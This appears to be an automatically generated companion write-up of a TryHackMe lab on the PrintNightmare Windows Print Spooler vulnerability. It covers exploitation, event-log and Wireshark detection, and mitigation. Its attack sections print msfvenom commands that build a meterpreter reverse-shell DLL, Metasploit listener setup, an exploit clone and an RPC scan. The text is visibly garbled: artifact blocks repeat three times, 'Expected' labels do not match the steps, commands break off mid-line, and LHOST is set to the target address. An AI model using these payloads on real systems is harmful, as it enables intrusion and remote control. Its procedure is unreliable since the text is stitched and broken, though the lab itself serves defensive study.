# PrintNightmare

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CA8A045A95030412`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: PrintNightmare.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/PrintNightmare.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

This room will cover the Printnightmare vulnerability from a offensive and defensive perspective. Per Microsoft, "A remote code execution vulnerability exists when the Windows Print Spooler service improperly performs privileged file operations. An attacker who successfully exploited this vulnerability could run arbitrary code with SYSTEM privileges. An attacker could then install programs; view, change, or delete data; or create new accounts with full user rights". Learning Objectives: In this room, you will learn what PrintNightmare vulnerability is, how to exploit and mitigate it. You will also learn the detection mechanisms using Windows Event Logs and Wireshark. Outcome: As a result, yo

## Concept

To better understand the PrintNightmare vulnerability (or any vulnerability), you should get into the habit of researching the vulnerabilities by reading Microsoft articles on any Windows-specific CVE or browsing through the Internet for community and vendor blogposts. There has been some confusion if the CVE-2021-1675 and CVE-2021-34527 are related to each other. They go under the same name: Windows Print Spooler Remote Code Execution Vulnerability and are both related to the Print Spooler. As Microsoft states in the FAQ, the PrintNightmare (CVE-2021-34527) vulnerability "is similar but distinct from the vulnerability that is assigned CVE-2021-1675. The attack vector is different as well."

## Objective

Reproduce the documented solution for PrintNightmare and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- A Proof of Concept is often a piece of code or an application that is used to demonstrate an idea or theory is possible. Proof of Concepts are often used to demonstrate vulnerabili
- Let's imagine the worst-case scenario that the THMdepartment was compromised a couple of days after the PoC for PrintNightmare was released, and you are THMdepartment's Threat Hunt
- https://github.com/cube0x0/CVE-2021-1675
- The attacker would most likely use rpcdump.py to scan for vulnerable hosts. After finding the vulnerable print server, the attacker can then execute the exploit code (similar to th
- Sygnia shared some advanced threat hunting tips to detect PrintNightmare. When hunting for PrintNightmare, you should look for the following:
- https://www.sygnia.co/demystifying-the-printnightmare-vulnerability
- Search for the spoolsv.exe process launching rundll32.exe as a child process without any command-line arguments
- Considering the usage of the pcAddPrinterDriverEx() function, you will mostly find the malicious DLL dropped into one of these folders %WINDIR%\system32\spool\drivers\x64\3\ folder

## Tools

python, strings, file, wireshark, git, smbclient, impacket

## Phases

### analysis: Remote Code Execution Vulnerability

To better understand the PrintNightmare vulnerability (or any vulnerability), you should get into the habit of researching the vulnerabilities by reading Microsoft articles on any Windows-specific CVE or browsing through the Internet for community and vendor blogposts. There has been some confusion if the CVE-2021-1675 and CVE-2021-34527 are related to each other. They go under the same name: Windows Print Spooler Remote Code Execution Vulnerability and are both related to the Print Spooler. As

Documented artifact:
PS C:\Users\User> Get-Service -Name Spooler

Status   Name               DisplayName
------   ----               -----------
Running  Spooler            Print Spooler

### analysis: Try it yourself!

To understand how the attack works and what logs and events are generated, you need to put the Black Hat on and run the attack on your own. But, of course, it requires permission from management to perform this attack in your employer's environment, even if it's an isolated environment. Fret not, you can perform the attack against the attached virtual machine and not in your employer's environment. Start the attached virtual machine. After a few minutes, your machine's IP should be: {target_ip}

Documented artifact:
Uninstall pyasn1

           
root@attackbox:~# pip uninstall pyasn1
Found existing installation: pyasn1 0.4.2
Uninstalling pyasn1-0.4.2:
  Would remove:
    /usr/lib/python3/dist-packages/pyasn1
    /usr/lib/python3/dist-packages/pyasn1-0.4.2.egg-info
Proceed (y/n)? y
  Successfully uninstalled pyasn1-0.4.2

**Expected:** Uninstall Impacket

           
root@attackbox:~# pip uninstall impacket
Found existing installation: impacket 0.9.21
Uninstalling impacket-0.9.21:
  Would remove:
	[...]
Proceed (y/n)? y
  Successfully uninstalled impacket-0.9.21
...
Create malicious DLL with Msfvenom

root@attackbox:~/Desktop/pn# msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o ~/Desktop/share/malicious.dll 
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of dll file: 5120 bytes
Saved as: /root/Desktop/share/malicious.dll
...
Configure a Metasploit listener

msf5 > use exploit/multi/handler 
[*] Using configured payload generic/shell_reverse_tcp
msf5 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf5 exploit(multi/handler) > set lhost {target_ip}
lhost => {target_ip} msf5 exploit(multi/handler) > set lport 4444
lport => 4444
msf5 exploit(multi/handler) >
...
Start the listener to accept incoming connections

msf5 exploit(m

### analysis: Try it yourself! (command 2)

To understand how the attack works and what logs and events are generated, you need to put the Black Hat on and run the attack on your own. But, of course, it requires permission from management to perform this attack in your employer's environment, even if it's an isolated environment. Fret not, you can perform the attack against the attached virtual machine and not in your employer's environment. Start the attached virtual machine. After a few minutes, your machine's IP should be: {target_ip}

Documented artifact:
Re-install pyasn1

           
root@attackbox:~# pip install pyasn1
Collecting pyasn1
  Downloading pyasn1-0.4.8-py2.py3-none-any.whl (77 kB)
Installing collected packages: pyasn1
Successfully installed pyasn1-0.4.8

**Expected:** Uninstall Impacket

           
root@attackbox:~# pip uninstall impacket
Found existing installation: impacket 0.9.21
Uninstalling impacket-0.9.21:
  Would remove:
	[...]
Proceed (y/n)? y
  Successfully uninstalled impacket-0.9.21
...
Create malicious DLL with Msfvenom

root@attackbox:~/Desktop/pn# msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o ~/Desktop/share/malicious.dll 
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of dll file: 5120 bytes
Saved as: /root/Desktop/share/malicious.dll
...
Configure a Metasploit listener

msf5 > use exploit/multi/handler 
[*] Using configured payload generic/shell_reverse_tcp
msf5 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf5 exploit(multi/handler) > set lhost {target_ip}
lhost => {target_ip} msf5 exploit(multi/handler) > set lport 4444
lport => 4444
msf5 exploit(multi/handler) >
...
Start the listener to accept incoming connections

msf5 exploit(m

### analysis: Try it yourself! (command 3)

To understand how the attack works and what logs and events are generated, you need to put the Black Hat on and run the attack on your own. But, of course, it requires permission from management to perform this attack in your employer's environment, even if it's an isolated environment. Fret not, you can perform the attack against the attached virtual machine and not in your employer's environment. Start the attached virtual machine. After a few minutes, your machine's IP should be: {target_ip}

Documented artifact:
Clone CVE-2021-1675 exploit from GitHub

root@attackbox:~/Desktop/pn# git clone https://github.com/tryhackme/CVE-2021-1675.git 
Cloning into 'CVE-2021-1675'...
remote: Enumerating objects: 173, done.
remote: Counting objects: 100% (173/173), done.
remote: Compressing objects: 100% (105/105), done.
remote: Total 173 (delta 62), reused 133 (delta 36), pack-reused 0
Receiving objects: 100% (173/173), 1.45 MiB | 452.00 KiB/s, done.
Resolving deltas: 100% (62/62), done.

**Expected:** Uninstall Impacket

           
root@attackbox:~# pip uninstall impacket
Found existing installation: impacket 0.9.21
Uninstalling impacket-0.9.21:
  Would remove:
	[...]
Proceed (y/n)? y
  Successfully uninstalled impacket-0.9.21
...
Create malicious DLL with Msfvenom

root@attackbox:~/Desktop/pn# msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o ~/Desktop/share/malicious.dll 
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of dll file: 5120 bytes
Saved as: /root/Desktop/share/malicious.dll
...
Configure a Metasploit listener

msf5 > use exploit/multi/handler 
[*] Using configured payload generic/shell_reverse_tcp
msf5 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf5 exploit(multi/handler) > set lhost {target_ip}
lhost => {target_ip} msf5 exploit(multi/handler) > set lport 4444
lport => 4444
msf5 exploit(multi/handler) >
...
Start the listener to accept incoming connections

msf5 exploit(m

### analysis: Indicators of Compromise

A Proof of Concept is often a piece of code or an application that is used to demonstrate an idea or theory is possible. Proof of Concepts are often used to demonstrate vulnerabilities Let's imagine the worst-case scenario that the THMdepartment was compromised a couple of days after the PoC for PrintNightmare was released, and you are THMdepartment's Threat Hunter. Your company suspects that an attacker used PrintNightmare to access the Domain Controller, and your task is to find evidence or in

Documented artifact:
┌──(root㉿kali)-[~/home/witty/Desktop/impacket]
└─# rpcdump.py @{target_ip} | egrep 'MS-RPRN|MS-PAR' 
Protocol: [MS-PAR]: Print System Asynchronous Remote Protocol 
Protocol: [MS-RPRN]: Print System Remote Protocol

### analysis: Detection: Windows Event Logs

Windows Event Logs are detailed records of security, system, and application notifications created by the Windows operating system. There are some logs that record events related to Print Spooler activity. Still, they might not be enabled by default and need to be configured using Windows Group Policy or Powershell. The logs related to Print Spooler Activity are: Microsoft-Windows-PrintService/Admin Microsoft-Windows-PrintService/Operational We can detect the PrintNightmare artifacts by looking

Documented artifact:
using event viewer , go to Applications and Services Logs -> Microsoft -> windows -> PrintService

and create a custom viewer (by log Application/Security,Setup,System,Forwarded... accept all and then search the other box in the same By log with Applications and Services Logs -> Microsoft -> windows -> PrintService, is ticked admin and operational)

and filter with event id like 316,808,811,31017,7031

there's 1 log with event ID 808
The print spooler failed to load a plug-in module C:\Windows\system32\spool\DRIVERS\x64\3\svch0st.dll, error code 0x45A. See the event user data for context information.

There's 1 log more with event ID 7031
The Print Spooler service terminated unexpectedly.  It has done this 1 time(s).  The following corrective action will be taken in 5000 milliseconds: Restart the service.

Let’s create a new custom view:
Using the sources Applications and Services Logs -> Microsoft -> windows -> Sysmon.
and event id 3

save filter to custom view l

**Expected:** show you unexpected termination of print spooler service).

### analysis: Detection: Packet Analysis

Packet captures (pcap) play a crucial role in detecting signs of compromise. If you are not familiar with Wireshark, no worries. You can learn more about Wireshark and how to analyze the packet captures by joining the Wireshark 101 room. It will be a lot of fun! Detecting the PrintNightmare attack, specifically to (CVE-2021-1675 and CVE-2021-34527) by analyzing the network traffic is not as easy as inspecting the artifacts like Windows Event Logs on the victim's machine. The attacker relies on a

**Expected:** using wiresharkt, find .local

Session Id: 0x0000200018000041 Acct:lowprivlarry Domain:WIN-1O0UJBNP9G7.printnightmare.local Host:

find .dll

Search Pattern: letmein.dll
[Tree: \\{target_ip}\sharez]

Encrypted SMB3 data
Data: eb4396d044014b5a79a0cf16c21a993b59bc46d4b209268c161505487f0ab353bf4a992e…

### analysis: Mitigation: Disable Print Spooler

It was not just a nightmare, and now you are 100% confident that it was a PrintNightmare attack on THMDepartment. You checked the other domain controllers on your network, and it appears that they are clean. It is not the end of the world just yet. You can still mitigate or defend against the attack by disabling the Print Spooler on all domain controllers and modify the registry settings (if applicable). How can you do it? https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-34527 Micr

Documented artifact:
PS C:\Users\User> Get-Service -Name Spooler

Status   Name               DisplayName
------   ----               -----------
Running  Spooler            Print Spooler

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `PrintNightmare.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/PrintNightmare.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
